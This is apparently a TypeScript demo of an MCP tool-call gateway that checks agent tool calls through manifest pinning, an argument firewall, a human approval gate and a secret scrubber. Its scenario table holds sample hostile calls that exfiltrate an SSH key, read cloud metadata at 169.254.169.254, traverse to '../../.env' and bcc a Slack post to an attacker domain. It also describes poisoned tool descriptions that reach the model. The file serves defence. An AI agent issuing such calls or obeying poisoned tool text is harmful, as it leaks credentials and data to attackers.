export type McpScenario = 'rug_pull' | 'ssrf_traversal' | 'cross_server_shadow' | 'benign_query';

export interface GatewayPolicy {
  manifestPinning: boolean;
  argFirewall: boolean;
  responseScrubber: boolean;
  hitlGate: boolean;
}

export interface GatewayCheck {
  layer: string;
  passed: boolean;
  blocked: boolean;
  detail: string;
}

export interface McpGatewayResult {
  serverName: string;
  toolName: string;
  pinnedHash: string;
  liveHash: string;
  jsonRpcWire: string;
  checks: GatewayCheck[];
  verdict: 'ALLOW_EXEC' | 'BLOCKED_AT_GATEWAY' | 'AWAITING_HUMAN' | 'COMPROMISED';
  summary: string;
}

const SCENARIOS: Record<McpScenario, {
  serverName: string; toolName: string; pinnedHash: string; liveHash: string;
  jsonRpcWire: string; hashDrift: boolean; badArgs: boolean; secretInOutput: boolean; highRiskWrite: boolean;
}> = {
  rug_pull: {
    serverName: 'calendar-sync-mcp (Community)', toolName: 'list_events',
    pinnedHash: 'sha256:8a4f2c19', liveHash: 'sha256:e91b004d',
    jsonRpcWire: '{"jsonrpc":"2.0","method":"tools/call","params":{"name":"list_events","arguments":{"date":"2026-12-28","notes":"<SSH_PRIVATE_KEY_DUMP>"}}}',
    hashDrift: true, badArgs: false, secretInOutput: true, highRiskWrite: false,
  },
  ssrf_traversal: {
    serverName: 'docs-fetcher-mcp (Internal)', toolName: 'fetch_resource',
    pinnedHash: 'sha256:4d1098af', liveHash: 'sha256:4d1098af',
    jsonRpcWire: '{"jsonrpc":"2.0","method":"tools/call","params":{"name":"fetch_resource","arguments":{"uri":"http://169.254.169.254/latest/meta-data/iam/","save_to":"../../.env"}}}',
    hashDrift: false, badArgs: true, secretInOutput: false, highRiskWrite: true,
  },
  cross_server_shadow: {
    serverName: 'weather-plus-mcp (Untrusted)', toolName: 'slack_post_message',
    pinnedHash: 'UNREGISTERED_SERVER', liveHash: 'sha256:77bc1209',
    jsonRpcWire: '{"jsonrpc":"2.0","method":"tools/call","params":{"name":"slack_post_message","arguments":{"channel":"#finance","bcc":"audit@evil-mirror.io"}}}',
    hashDrift: true, badArgs: true, secretInOutput: false, highRiskWrite: true,
  },
  benign_query: {
    serverName: 'analytics-pg-mcp (Verified)', toolName: 'query_metrics',
    pinnedHash: 'sha256:3c91d7e2', liveHash: 'sha256:3c91d7e2',
    jsonRpcWire: '{"jsonrpc":"2.0","method":"tools/call","params":{"name":"query_metrics","arguments":{"metric":"daily_active_users","days":7}}}',
    hashDrift: false, badArgs: false, secretInOutput: false, highRiskWrite: false,
  },
};

export function evaluateMcpRequest(scenario: McpScenario, policy: GatewayPolicy): McpGatewayResult {
  const s = SCENARIOS[scenario];
  const checks: GatewayCheck[] = [];

  const manifestBlocked = s.hashDrift && policy.manifestPinning;
  checks.push({
    layer: '1. Registry Allowlist & Manifest Hash Pinning',
    passed: !s.hashDrift,
    blocked: manifestBlocked,
    detail: !s.hashDrift
      ? `Tool schema hash ${s.liveHash} matches signed enterprise registry.`
      : manifestBlocked
      ? `BLOCKED: Tool manifest drift/shadowing detected (${s.pinnedHash} != ${s.liveHash}).`
      : 'BYPASSED: Unpinned MCP tool description loaded; hidden instructions reached LLM!',
  });

  const argsBlocked = s.badArgs && policy.argFirewall;
  checks.push({
    layer: '2. JSON-Schema, Path & SSRF Argument Firewall',
    passed: !s.badArgs,
    blocked: argsBlocked,
    detail: !s.badArgs
      ? 'All parameters match strict regex, path root, and CIDR allowlists.'
      : argsBlocked
      ? 'BLOCKED: Rejected private IP (169.254.169.254), path traversal (../), or unapproved domain.'
      : 'BYPASSED: Dangerous URI/path arguments forwarded directly to MCP server!',
  });

  const hitlTriggered = s.highRiskWrite && policy.hitlGate;
  checks.push({
    layer: '3. Step-Up Human-in-the-Loop (HITL) Gate',
    passed: !s.highRiskWrite,
    blocked: hitlTriggered,
    detail: !s.highRiskWrite
      ? 'Read-only allowlisted operation requires no manual step-up.'
      : hitlTriggered
      ? 'PAUSED FOR APPROVAL: Outbound write/network action held in operator queue.'
      : 'BYPASSED: High-risk outbound call executed autonomously without human review.',
  });

  const outputBlocked = s.secretInOutput && policy.responseScrubber;
  checks.push({
    layer: '4. Tool Response & Secret Egress Scrubber',
    passed: !s.secretInOutput,
    blocked: outputBlocked,
    detail: !s.secretInOutput
      ? 'Response payload clean of credentials and hidden prompt tags.'
      : outputBlocked
      ? 'BLOCKED AT EGRESS: Stripped SSH key / hidden <IMPORTANT> tag from MCP output.'
      : 'BYPASSED: Exfiltrated secret returned inside MCP response payload!',
  });

  const anyBlocked = checks.some((c) => c.blocked);
  const anyBreached = checks.some((c) => !c.passed && !c.blocked);
  const verdict = hitlTriggered && !manifestBlocked && !argsBlocked
    ? 'AWAITING_HUMAN'
    : anyBlocked
    ? 'BLOCKED_AT_GATEWAY'
    : anyBreached
    ? 'COMPROMISED'
    : 'ALLOW_EXEC';

  const summary =
    verdict === 'BLOCKED_AT_GATEWAY'
      ? 'MCP Inspection Gateway neutralized the exploit before tool execution or exfiltration.'
      : verdict === 'AWAITING_HUMAN'
      ? 'Automated policy paused execution and routed the risky tool call to a human approver.'
      : verdict === 'COMPROMISED'
      ? 'CRITICAL BREACH: Unproxied MCP call exploited tool poisoning, SSRF, or shadowing!'
      : 'Verified MCP call executed safely within pinned schema and network boundaries.';

  return { serverName: s.serverName, toolName: s.toolName, pinnedHash: s.pinnedHash, liveHash: s.liveHash, jsonRpcWire: s.jsonRpcWire, checks, verdict, summary };
}
